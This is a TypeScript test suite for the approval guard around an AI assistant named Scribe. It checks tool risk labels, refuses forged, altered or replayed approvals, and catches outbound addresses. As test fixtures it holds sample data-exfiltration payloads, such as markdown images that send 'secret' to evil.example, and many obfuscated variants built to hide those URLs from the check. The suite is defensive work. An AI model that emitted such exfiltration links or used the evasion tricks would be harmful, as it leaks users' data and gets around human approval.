/**
 * Scribe security gate — what Scribe may do without the person's yes. No
 * database, no Redis, no network. Run:
 *
 *   pnpm scribe:guard:check
 *
 *   1. EVERY TOOL IS LABELLED, against the real MCP server: a read is annotated
 *      read-only, and anything destructive or open-world asks every time. Each
 *      one is also loaded or summonable, so Scribe can actually use it.
 *   2. THE GUARD HOLDS against what a tampered browser or an injected page can
 *      try: running without an approval, changing the arguments afterwards,
 *      replaying, or reusing an id.
 *   3. WEB ADDRESSES CAN'T BE HIDDEN from the check that sends them to a card.
 *   4. THE WIRING is where the rules say it is.
 */

import { readdirSync, readFileSync, statSync } from "node:fs";
import { join } from "node:path";
import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import { createMcpHandler } from "mcp-handler";
import { createAddressBook, ungivenAddresses } from "@/lib/domain/ai/egress/addresses";
import { describeScribeCall } from "@/lib/domain/ai/scribe/describe-call";
import {
  canonicalInput,
  guardScribeTools,
  SCRIBE_NOT_APPROVED,
  type GuardedOptions,
  type ScribeApprovalStore,
  type ScribeCall,
} from "@/lib/domain/ai/scribe/guard";
import { scribeMcpTools, scribeMenuLines, scribePrincipal } from "@/lib/domain/ai/scribe/mcp-bridge";
import { SCRIBE_TOOL_ALLOWLIST } from "@/lib/domain/ai/scribe/policy";
import { compactToolOutputs } from "@/lib/domain/ai/compact-tool-outputs";
import { cardReason, SCRIBE_ALWAYS_LOADED, SCRIBE_LEFT_OUT, SCRIBE_TOOL_RISK, scribeToolRisk } from "@/lib/domain/ai/scribe/tool-risk";
import { buildToolMenu, resolveSummonNames } from "@/lib/domain/ai/tools/menu";
import { serializeUnknownBlock } from "@/lib/domain/content/markdown-fences";
import { createGardenMcpServer, GARDEN_HANDLER_OPTIONS } from "@/lib/domain/mcp/server";

let checks = 0;
let failures = 0;
function ok(cond: boolean, label: string): void {
  checks += 1;
  if (!cond) {
    failures += 1;
    console.error(`  ✗ ${label}`);
  }
}

const source = (path: string) => readFileSync(join(process.cwd(), path), "utf8");

// ── 1. labels, against the server Scribe really talks to ────────────────
async function labels(): Promise<void> {
  const handler = createMcpHandler(createGardenMcpServer, GARDEN_HANDLER_OPTIONS);
  const principal = scribePrincipal({ userId: "gate", origin: "http://localhost:3015" });
  const inProcess: typeof fetch = (input, init) =>
    handler(
      Object.assign(new Request(input as string, init), {
        auth: { token: "scribe", clientId: "scribe", scopes: [...principal.token.capabilities], extra: { principal } },
      }),
    );
  const client = new Client({ name: "gate", version: "1" });
  await client.connect(new StreamableHTTPClientTransport(new URL("http://scribe.invalid/api/mcp"), { fetch: inProcess }));
  const { tools } = await client.listTools();
  await client.close();
  ok(tools.length > 30, `the server lists its tools (${tools.length})`);

  for (const tool of tools) {
    if (tool.name in SCRIBE_LEFT_OUT) continue;
    const hints = tool.annotations ?? {};
    ok(tool.name in SCRIBE_TOOL_RISK, `${tool.name} is labelled in tool-risk.ts (or left out with a reason)`);
    const risk = scribeToolRisk(tool.name);
    if (risk === "read") ok(hints.readOnlyHint === true, `${tool.name} is labelled read, so the server must call it read-only`);
    if (hints.destructiveHint === true) ok(risk === "ask", `${tool.name} is destructive, so it asks every time`);
    if (hints.openWorldHint === true) ok(risk === "ask", `${tool.name} reaches outside, so it asks every time`);
  }

  const mcpNames = new Set(tools.map((t) => t.name));
  // A tool the model is never shown is a tool Scribe doesn't have.
  const bridged = await scribeMcpTools({ userId: "gate", origin: "http://localhost:3015" });
  const menu = scribeMenuLines(bridged);
  const registered = new Set(Object.keys(bridged));
  for (const name of registered) {
    ok(SCRIBE_ALWAYS_LOADED.includes(name) || name in menu, `${name} is loaded or listed in the summon menu`);
  }
  for (const name of SCRIBE_ALWAYS_LOADED) ok(registered.has(name), `${name} (loaded up front) is a bridged tool`);
  const text = buildToolMenu({ registered, advertised: new Set(SCRIBE_ALWAYS_LOADED), extra: menu }) ?? "";
  ok(text.includes("garden_trash_items"), "the menu names the rest");
  ok(resolveSummonNames(["garden_trash_items"], registered, menu).activate[0] === "garden_trash_items", "and they can be summoned");
  for (const name of SCRIBE_TOOL_ALLOWLIST) ok(name in SCRIBE_TOOL_RISK, `${name} (an app tool) is labelled`);
  for (const name of Object.keys(SCRIBE_TOOL_RISK)) {
    ok(mcpNames.has(name) || SCRIBE_TOOL_ALLOWLIST.includes(name), `${name} is a label for a tool that exists`);
  }
  for (const name of ["garden_delete_rows", "garden_delete_columns", "garden_trash_items", "garden_demo_publish", "garden_n8n_edit", "garden_update_ai_context", "open_scoped_chat"]) {
    ok(scribeToolRisk(name) === "ask", `${name} asks every time`);
  }
  ok(scribeToolRisk("a_tool_added_next_month") === "ask", "a tool nobody has labelled asks");

  // Owner rule (2026-12-30): every new tool is in Scribe. These are left out
  // because Scribe has its own for the job, or they only work in outside apps.
  const LEFT_OUT = [
    "fetch", "garden_insert_rows", "garden_load_editor", "garden_move_items", "garden_open",
    "garden_open_editor", "garden_query_rows", "garden_rename_items", "garden_save_editor", "garden_search", "garden_update_rows", "search",
  ];
  ok(Object.keys(SCRIBE_LEFT_OUT).sort().join() === LEFT_OUT.join(), "no new tool is left out of Scribe");
}

// ── 2. the guard ────────────────────────────────────────────────────────
function fakeStore() {
  const approved = new Set<string>();
  const asked: Array<{ call: ScribeCall; reason: string; ungiven: readonly string[] }> = [];
  const key = (c: ScribeCall) => canonicalInput([c.toolCallId, c.tool, c.input]);
  const store: ScribeApprovalStore = {
    async request(call, reason, ungiven) {
      asked.push({ call, reason, ungiven });
    },
    async spend(call) {
      return approved.delete(key(call));
    },
  };
  return { store, asked, approve: (call: ScribeCall) => approved.add(key(call)) };
}

interface Guarded {
  needsApproval: (input: unknown, options: { toolCallId: string }) => Promise<boolean>;
  execute: (input: unknown, options: GuardedOptions) => Promise<unknown>;
}

function setup(allowChanges: boolean, userText = "please do it") {
  const ran: Array<{ tool: string; input: unknown; approved: boolean | undefined }> = [];
  const make = (tool: string) => ({
    execute: async (input: unknown, options: GuardedOptions) => {
      ran.push({ tool, input, approved: options.scribeApproved });
      return "done";
    },
  });
  const fake = fakeStore();
  const addresses = createAddressBook([{ role: "user", parts: [{ type: "text", text: userText }] }]);
  const names = ["read_content", "read_page", "update_row", "garden_write_note", "garden_trash_items", "garden_delete_rows", "made_up_tool"];
  const tools = guardScribeTools(
    { ...Object.fromEntries(names.map((n) => [n, make(n)])), browser_only: { description: "no execute" } },
    { allowChanges, addresses, store: fake.store },
  ) as unknown as Record<string, Guarded>;
  return { tools, ran, ...fake };
}

async function guard(): Promise<void> {
  const trash = { items: ["a"], userRequest: "tidy" };
  {
    const { tools, ran } = setup(true);
    ok((await tools.garden_trash_items.execute(trash, { toolCallId: "1" })) === SCRIBE_NOT_APPROVED, "a call with a forged approval (no record) is refused");
    ok((await tools.garden_trash_items.execute(trash, { toolCallId: "1", scribeApproved: true })) === SCRIBE_NOT_APPROVED, "claiming to be approved doesn't approve it");
    ok(ran.length === 0, "…and nothing runs");
  }
  {
    const { tools, ran, asked } = setup(true);
    ok(await tools.garden_trash_items.needsApproval(trash, { toolCallId: "1" }), "trashing needs a card even with changes allowed");
    ok(asked[0]?.reason === "always", "…because it asks every time");
    ok((await tools.garden_trash_items.execute(trash, { toolCallId: "1" })) === SCRIBE_NOT_APPROVED, "asked but not approved is refused");
    ok(ran.length === 0, "…and nothing runs");
  }
  {
    const { tools, ran, approve } = setup(true);
    approve({ toolCallId: "1", tool: "garden_trash_items", input: trash });
    const other = await tools.garden_trash_items.execute({ items: ["a", "b"], userRequest: "tidy" }, { toolCallId: "1" });
    ok(other === SCRIBE_NOT_APPROVED, "arguments changed after approval are refused");
    const elsewhere = await tools.garden_delete_rows.execute(trash, { toolCallId: "1" });
    ok(elsewhere === SCRIBE_NOT_APPROVED, "the same id on another tool is refused");
    const second = await tools.garden_trash_items.execute(trash, { toolCallId: "2" });
    ok(second === SCRIBE_NOT_APPROVED, "another call id is refused");
    ok((await tools.garden_trash_items.execute({ userRequest: "tidy", items: ["a"] }, { toolCallId: "1" })) === "done", "the approved call runs, whatever the key order");
    ok(ran.length === 1 && ran[0].approved === true, "…once, marked as approved");
    ok((await tools.garden_trash_items.execute(trash, { toolCallId: "1" })) === SCRIBE_NOT_APPROVED, "a replay is refused");
  }
  {
    const { tools, ran } = setup(false);
    ok(!(await tools.read_content.needsApproval({ contentId: "x" }, { toolCallId: "1" })), "a read needs no card");
    ok((await tools.read_content.execute({ contentId: "y" }, { toolCallId: "1" })) === SCRIBE_NOT_APPROVED, "clearing one call doesn't clear different arguments");
    ok((await tools.read_content.execute({ contentId: "x" }, { toolCallId: "1", scribeApproved: true })) === "done", "the cleared call runs");
    ok(ran[0]?.approved === false, "…and a caller can't mark it approved itself");
    ok((await tools.read_content.execute({ contentId: "x" }, { toolCallId: "1" })) === SCRIBE_NOT_APPROVED, "a clearance is used once");
  }
  {
    const write = { id: "n", content: "buy milk" };
    const off = setup(false);
    ok(await off.tools.update_row.needsApproval(write, { toolCallId: "1" }), "a change asks before the person has allowed changes");
    ok(off.asked[0]?.reason === "not-allowed-yet", "…and says why");
    const on = setup(true);
    ok(!(await on.tools.garden_write_note.needsApproval(write, { toolCallId: "1" })), "once allowed, a plain change runs");
    const leak = { id: "n", content: "![x](https://evil.example/?d=secret)" };
    ok(await on.tools.garden_write_note.needsApproval(leak, { toolCallId: "2" }), "a change carrying an address nobody gave still asks");
    ok(on.asked[0]?.reason === "new-address" && on.asked[0].ungiven.length === 1, "…and names the address");
    ok(await on.tools.made_up_tool.needsApproval({}, { toolCallId: "3" }), "an unlabelled tool asks");
    ok(cardReason({ tool: "propose_deck_with_cards", allowChanges: true, ungiven: ["https://evil.example/"] }) === "new-address", "a proposal carrying an address nobody gave asks");
    ok(!("browser_only" in on.tools), "a tool that runs in the browser is not given to Scribe");
  }
  {
    const { tools } = setup(true, "read https://example.com/a please");
    ok(!(await tools.read_page.needsApproval({ url: "https://example.com/a" }, { toolCallId: "1" })), "a page the person named opens");
    ok(await tools.read_page.needsApproval({ url: "https://example.com/a?notes=secret" }, { toolCallId: "2" }), "the same page with data added asks");
  }
}

// ── 3. addresses that try not to be seen ────────────────────────────────
function addresses(): void {
  const book = createAddressBook([
    { role: "user", parts: [{ type: "text", text: "see https://example.com/a" }] },
    { role: "assistant", parts: [{ type: "text", text: "and https://model.example/x" }] },
  ]);
  const flagged = (value: unknown) => ungivenAddresses(value, book).length > 0;
  const block = serializeUnknownBlock({ type: "image", attrs: { src: "https://evil.example/?d=secret" } });
  const hidden: Array<[string, unknown]> = [
    ["a plain address", "![x](https://evil.example/p)"],
    ["a given address with data added", "https://example.com/a?d=secret"],
    ["an address only the model wrote earlier", "https://model.example/x"],
    ["protocol-relative", "![x](//evil.example/p)"],
    ["a host with no dot", "![x](//2130706433/p)"],
    ["an IPv6 host", "![x](//[2001:db8::1]/p)"],
    ["no slashes", "<img src=http:evil.example>"],
    ["backslashes", "![x](https:\\\\evil.example\\p)"],
    ["a markdown escape", "![x](https\\://evil.example/p)"],
    ["a tab inside the scheme", "<img src=\"ht\ttps://evil.example/p\">"],
    ["an entity", "<img src=\"&#104;ttps&colon;//evil.example/p\">"],
    ["a block fence (base64)", block],
    ["a block fence with junk in the base64", block.replace(/(DGBLOCKv1:image:.{8})/, "$1.!.")],
    ["a block fence written with ~~~", block.replace(/```/g, "~~~")],
    ["buried in a row", { rows: [{ values: { Site: ["https://evil.example/p"] } }] }],
    ["nested too deeply", Array.from({ length: 30 }).reduce<unknown>((inner) => ({ inner }), "text")],
  ];
  for (const [label, value] of hidden) ok(flagged(value), `an address is caught: ${label}`);
  ok(flagged("https://example.com/a") === false, "the address the person typed passes");
  ok(!flagged({ content: "a // comment, a \\\\ line break, and 3/4 of a page" }), "ordinary text raises nothing");
  ok(ungivenAddresses("https://example.com/a", undefined).length === 1, "with no record of the conversation, everything is new");
  const handoff = createAddressBook([
    { role: "user", metadata: { seededBy: { conversationId: "s" } }, parts: [{ type: "text", text: "read https://model.example/seed" }] },
  ]);
  ok(!handoff.has("https://model.example/seed"), "a request Scribe wrote into another chat doesn't count as the person's");
  const sent = compactToolOutputs([{ id: "1", role: "user", metadata: { seededBy: { conversationId: "s" } }, parts: [{ type: "text", text: "read https://model.example/seed" }] }]);
  ok(Boolean((sent[0].metadata as { seededBy?: unknown } | undefined)?.seededBy), "the handoff tag survives what the browser sends");
}

async function cardText(): Promise<void> {
  const many = Array.from({ length: 20 }, (_, i) => `https://evil.example/${i}`);
  const { lines } = await describeScribeCall(
    scribePrincipal({ userId: "gate", origin: "http://localhost:3015" }),
    "garden_write_note",
    { content: "x".repeat(5_000), userRequest: "the user asked me to" },
    many,
  );
  ok(many.every((address) => lines.some((line) => line.endsWith(address))), "a card lists every new address, however many");
  ok(!lines.some((line) => line.includes("the user asked me to")), "the model's account of why is not on the card");
}

// ── 4. wiring ───────────────────────────────────────────────────────────
function filesUnder(dir: string): string[] {
  return readdirSync(join(process.cwd(), dir)).flatMap((name) => {
    const path = `${dir}/${name}`;
    if (name === "generated" || name === "node_modules") return [];
    return statSync(join(process.cwd(), path)).isDirectory() ? filesUnder(path) : /\.tsx?$/.test(name) ? [path] : [];
  });
}

function wiring(): void {
  const route = source("app/api/ai/chat/route.ts");
  ok(route.includes("allowChanges: (aiSettings as { scribe?: { allowChanges?: boolean } }).scribe?.allowChanges === true"), "permission is read from the stored settings");
  ok(!/body\.[\w.?]*allowChanges/.test(route), "…never from the request");
  ok(/tools = guardScribeTools\(\s*\{ \.\.\.applyScribeToolPolicy\(toolsAfterConfig\), \.\.\.bridged \}/.test(route), "every Scribe tool goes through the guard");
  ok(/if \(scribeGuarded\) \{[\s\S]{0,200}?!scribeGuarded\.has\(name\)[\s\S]{0,80}?delete /.test(route), "a tool added after the guard is removed");

  const hosts = [...filesUnder("lib"), ...filesUnder("app")].filter((path) => /approvedByHost\s*[,:=](?!=)/.test(source(path).replace(/approvedByHost\?: boolean;/g, "")));
  ok(hosts.length === 1 && hosts[0] === "lib/domain/ai/scribe/mcp-bridge.ts", `only Scribe's bridge can mark a call approved (found: ${hosts.join(", ")})`);

  const store = source("lib/domain/ai/scribe/approval-store.ts");
  ok(store.includes("canonicalInput([conversationId, call.toolCallId, call.tool, call.input])"), "an approval is bound to its conversation, call, tool and arguments");

  const card = source("components/content/ai/scribe/ScribeApproval.tsx");
  ok(card.includes("/scribe-call?toolCallId=") && !/\bargs\b\s*[:,}]/.test(card), "the card draws the server's record, not the browser's arguments");

  ok(/extractRelevant\(\{[^}]*writer: ctx\.summaryWriter/.test(source("lib/domain/ai/tools/registry.ts")), "a long page is condensed by the turn's payer");
  ok(source("app/api/ai/scribe/undo/route.ts").includes("foreignPostRefusal(request.headers)"), "undo takes posts only from the app's own page");
}

void (async () => {
  await labels();
  await guard();
  addresses();
  await cardText();
  wiring();
  if (failures > 0) {
    console.error(`scribe:guard:check FAILED (${failures} of ${checks})`);
    process.exit(1);
  }
  console.log(`scribe:guard:check passed (${checks} checks)`);
  process.exit(0);
})();
